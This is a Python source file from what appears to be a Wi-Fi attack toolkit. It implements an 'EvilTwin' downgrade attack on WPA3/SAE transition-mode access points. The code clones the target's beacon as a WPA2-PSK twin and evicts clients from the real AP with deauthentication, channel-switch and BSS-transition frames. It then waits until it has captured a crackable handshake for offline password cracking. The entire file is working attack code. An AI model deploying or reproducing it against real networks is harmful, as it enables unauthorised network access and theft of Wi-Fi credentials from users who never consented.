"""EvilTwin: downgrade attack against WPA3/SAE transition-mode APs. Punt the client onto a WPA2-PSK
twin so it re-associates with PSK (a crackable M2) instead of SAE.
"""
from __future__ import annotations

import asyncio
import logging
import os
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Optional

from wifit3.campaigns import treelog
from wifit3.dot11 import str_to_mac
from wifit3.dot11.ap import ChannelSwitch, Encryption, build_beacon, parse_bss_config
from wifit3.dot11.pmf import PmfPosture
from wifit3.dot11.rsn import SAE_AKM_SUITES
from wifit3.crack.handshake import PSK_CAPTURE_AKMS, crackable_captures
from wifit3.models import AccessPoint
from wifit3.wlan.array import WlanArray
from wifit3.wlan.lease import Lease
from wifit3.campaigns.campaign import Campaign
from wifit3.campaigns.eviltwin.fake_ap import ClientPhase, FakeAP
from wifit3.campaigns.eviltwin.punter import Punter, PuntMode, BURST_SIZE, FRAME_GAP_SEC

logger = logging.getLogger(__name__)

_POLL_SEC = 0.25
_COLLISION_CHECK_SEC = 2.0


def csa_target_channel(ap_channel: int, preferred: Optional[int] = None) -> int:
    """``preferred`` when set and not ``ap_channel``, else a valid decoy in the AP's own band it isn't
    on (a CSA to ``ap_channel`` itself does nothing, so ``preferred == ap_channel`` also falls back)."""
    if preferred is not None and preferred != ap_channel:
        return preferred
    if ap_channel > 14:                       # 5GHz
        return 40 if ap_channel == 36 else 36
    return 6 if ap_channel == 1 else 1


def default_punt_modes(ap: AccessPoint) -> tuple[PuntMode, ...]:
    """CSA alone when PMF is required or invalid (robust-frame punts blocked); otherwise all three."""
    if ap.pmf_posture in (PmfPosture.REQUIRED, PmfPosture.INVALID):
        return (PuntMode.CSA,)
    return (PuntMode.DEAUTH, PuntMode.CSA, PuntMode.BTM)


_PHASE_TEXT = {ClientPhase.AUTHED: "authenticated", ClientPhase.ASSOCED: "associated"}


@dataclass(frozen=True)
class EvilTwinInput:
    """The modal's output: which interfaces host and punt, and how."""
    twin_iface: object
    punt_iface: object                       # may equal twin_iface (single-card)
    twin_channel: int
    twin_bssid: str                          # the twin's BSSID; equal to the target's spoofs it
    ssid_bytes: bytes                        # the twin's SSID as sent
    punt_modes: tuple[PuntMode, ...] = ()    # enabled eviction techniques; empty = host only
    csa_channel: Optional[int] = None        # None resolves off the twin channel (see _make_punter)
    punt_period_sec: Optional[float] = 30.0  # None never punts (host only)
    punt_once: bool = False


class EvilTwinCampaign(Campaign):
    button_id: str = "btn-eviltwin"
    key: str = "eviltwin"
    idle_label: str = "EvilTwin"
    run_label: str = "Stop EvilTwin"
    idle_variant: str = "primary"
    run_variant: str = "error"

    @classmethod
    def visible(cls, ap: AccessPoint) -> bool:
        return bool(ap.ssid) and bool(ap.akm_suites)

    @classmethod
    def ineligible_reason(cls, ap: AccessPoint) -> Optional[str]:
        if not (PSK_CAPTURE_AKMS | SAE_AKM_SUITES) & set(ap.akm_suites):
            return "Needs a PSK or SAE network"
        if not ap.rsn_valid:
            return "Needs a WPA2/WPA3 network"
        if not ap.last_beacon_frame:
            return "no beacon captured yet"
        return None

    def status_under_card(self) -> str:
        return "● EvilTwin"

    def status_headlines(self, vault) -> list[str]:
        from wifit3.persist.config import Config
        if self.captured:
            return [treelog.on_green("✓ Handshake captured (M1+M2)"),
                    f"[dim]saved to {Path(Config.captures_dir)}{os.sep}[/dim]"]
        if self.fakeap is None:
            return [f"[bold cyan]EvilTwin starting…[/bold cyan] on CH {self.twin_channel}"]
        stats = self.fakeap.stats
        return [f"[bold cyan]EvilTwin active[/bold cyan] on CH {self.twin_channel}",
                f"[dim]auth:{stats.auth} · assoc:{stats.assoc} · M2:{stats.m2}[/dim]",
                f"[dim]probes: {stats.probes_direct} direct · "
                f"{stats.probes_wildcard} wildcard[/dim]"]

    def __init__(self, array: WlanArray, ap: AccessPoint, evil_input: EvilTwinInput):
        if not ap.last_beacon_frame:
            raise ValueError("EvilTwin needs a captured beacon to clone; none seen yet.")
        if not ap.ssid:
            raise ValueError("EvilTwin needs a known SSID: target is hidden.")
        super().__init__(array, ap)
        self.ssid_bytes = evil_input.ssid_bytes
        self.target_channel = ap.channel
        self.twin_iface = evil_input.twin_iface
        self.punt_iface = evil_input.punt_iface
        self.twin_channel = evil_input.twin_channel
        self.twin_bssid = evil_input.twin_bssid.lower()
        self.same_bssid = self.twin_bssid == ap.bssid
        self.punt_period_sec = evil_input.punt_period_sec
        self.punt_once = evil_input.punt_once
        self.real_beacon = ap.last_beacon_frame
        self.twin_bss = parse_bss_config(self.real_beacon, self.twin_channel,
                                         None if self.same_bssid else str_to_mac(self.twin_bssid),
                                         encryption=Encryption.WPA2_PSK, ssid=self.ssid_bytes)
        target_tsf = int.from_bytes(self.real_beacon[24:32], "little")
        self.twin_beacon = build_beacon(self.twin_bss, target_tsf)
        self.tsf_zero = ap.last_beacon_time - target_tsf / 1_000_000
        self.punter = self._make_punter(evil_input, ap.bssid)
        self.fakeap: Optional[FakeAP] = None
        self.twin_lease: Optional[Lease] = None
        self.punt_lease: Optional[Lease] = None
        self.error: Optional[str] = None
        self.captured = False
        self._logged_phases: dict[str, ClientPhase] = {}
        self.captures_before_start: set[tuple[str, str, bytes]] = set()

    def _make_punter(self, evil_input: EvilTwinInput, target_bssid: str) -> Optional[Punter]:
        if not evil_input.punt_modes:
            return None
        csa_channel = csa_target_channel(self.target_channel, evil_input.csa_channel or self.twin_channel)
        return Punter(evil_input.punt_modes, self.real_beacon, str_to_mac(target_bssid), csa_channel,
                      str_to_mac(self.twin_bssid), self.twin_channel, self.target_channel)

    async def _loop(self) -> None:
        self.captures_before_start = self._crackable_captures()
        async with self.array.lease(iface=self.twin_iface, channel=self.twin_channel, active_monitor=False):
            collides = await self.array.wait_until(self._twin_bssid_collides, _COLLISION_CHECK_SEC)
        if collides:
            self.error = f"{self.twin_bssid} already beaconing on CH {self.twin_channel}"
            return
        self.twin_lease = self.array.lease(iface=self.twin_iface, channel=self.twin_channel,
                                           fake_mac=self.twin_bss.bssid, bssid=self.twin_bss.bssid,
                                           register_mac=False)
        await self.twin_lease.acquire()
        if self.punt_iface is not self.twin_iface:
            self.punt_lease = self.array.lease(iface=self.punt_iface, channel=self.target_channel,
                                               active_monitor=False)
            await self.punt_lease.acquire()
        self.fakeap = FakeAP(self.twin_iface, self.twin_bss, self.tsf_zero,
                             rx_source=self.twin_iface,
                             record_m1=self.array.record_injected_eapol)
        if self.same_bssid:
            self.array.ignore_stray_beacons(self.twin_bssid, self.twin_channel)
        else:
            self.array.mark_evil_twin(self.twin_bssid)
            self.array.record_injected_beacon(self.twin_beacon, self.twin_iface.name, self.twin_channel)
        await self.fakeap.start()

        if self._should_punt(False):
            modes = " + ".join(mode.value for mode in self.punter.modes)
            self.log(treelog.branch(f"Punting clients [dim]({modes}, ch {self.target_channel})[/dim]"))
        self.log(treelog.branch("waiting for clients to connect…"))
        punted = False
        while not self.stopped:
            self._log_client_progress()
            if self._has_crackable_capture():
                self.captured = True
                break
            if self._should_punt(punted):
                await self.punter.punt(self.punt_iface, self._target_clients())
                punted = True
            await self._sleep_between_bursts(self.punt_period_sec or _POLL_SEC)

    def _twin_bssid_collides(self) -> bool:
        """An AP other than our own twins beacons the twin BSSID on the twin channel."""
        for ap in self.array.get_access_points(include_eviltwin=False):
            if ap.bssid == self.twin_bssid and ap.channel == self.twin_channel:
                return True
        return False

    def _target_clients(self) -> list[bytes]:
        """MACs associated to the real target AP: the STAs a BTM punt steers to the twin."""
        target = self.ap.bssid.lower()
        return [str_to_mac(c.mac) for c in self.array.clients.values()
                if (c.bssid or "").lower() == target]

    def _should_punt(self, already_punted: bool) -> bool:
        if self.punter is None or self.punt_period_sec is None:
            return False
        return not (self.punt_once and already_punted)

    async def _sleep_between_bursts(self, seconds: float) -> None:
        """Sleep up to ``seconds``, waking early on stop or a capture."""
        elapsed = 0.0
        while elapsed < seconds and not self.stopped and not self._has_crackable_capture():
            await asyncio.sleep(_POLL_SEC)
            elapsed += _POLL_SEC
            self._log_client_progress()

    def _log_client_progress(self) -> None:
        """A branch per client as it first authenticates and associates to the twin."""
        for client, progress in list(self.fakeap.stats.clients.items()):
            for phase, text in _PHASE_TEXT.items():
                if self._logged_phases.get(client, 0) < phase <= progress.phase:
                    self.log(treelog.branch(f"client [bold]{client}[/bold] {text}"))
            self._logged_phases[client] = progress.phase

    def _has_crackable_capture(self) -> bool:
        return bool(self._crackable_captures() - self.captures_before_start)

    def _crackable_captures(self) -> set[tuple[str, str, bytes]]:
        """(bssid, client, ANonce or PMKID) per crackable capture. Twin BSSID holds our forged M2;
        the target BSSID holds any real 4-way / PMKID after a punt."""
        captures = set()
        for bssid in {self.twin_bssid, self.ap.bssid.lower()}:
            ap = self.array.access_points.get(bssid)
            if ap is not None:
                captures |= {(bssid, client, key) for client, key in crackable_captures(ap)}
        return captures

    async def teardown(self) -> None:
        try:
            if self.fakeap is not None:
                try:
                    await self.fakeap.stop()  # stop the WPA2 beacon + responder first
                finally:
                    await self._csa_return()  # then announce the switch-back, uninterleaved
        finally:
            if self.same_bssid:
                self.array.stop_ignoring_stray_beacons(self.twin_bssid)
            if self.punt_lease is not None:
                await self.punt_lease.release()
            if self.twin_lease is not None:
                await self.twin_lease.release()

    async def _csa_return(self) -> None:
        """CSA the twin-channel clients back to the target's channel, counting down to the switch."""
        if self.twin_channel == self.target_channel:
            return
        try:
            for count in range(BURST_SIZE - 1, -1, -1):
                tsf = int((time.monotonic() - self.tsf_zero) * 1_000_000)   # the twin BSS's own clock
                switch = ChannelSwitch(self.target_channel, count)
                await self.twin_iface.send_no_wait(build_beacon(self.twin_bss, tsf, switch))
                await asyncio.sleep(FRAME_GAP_SEC)
        except Exception:
            logger.exception("EvilTwin: CSA back to CH %d failed on %s", self.target_channel, self.twin_iface.name)
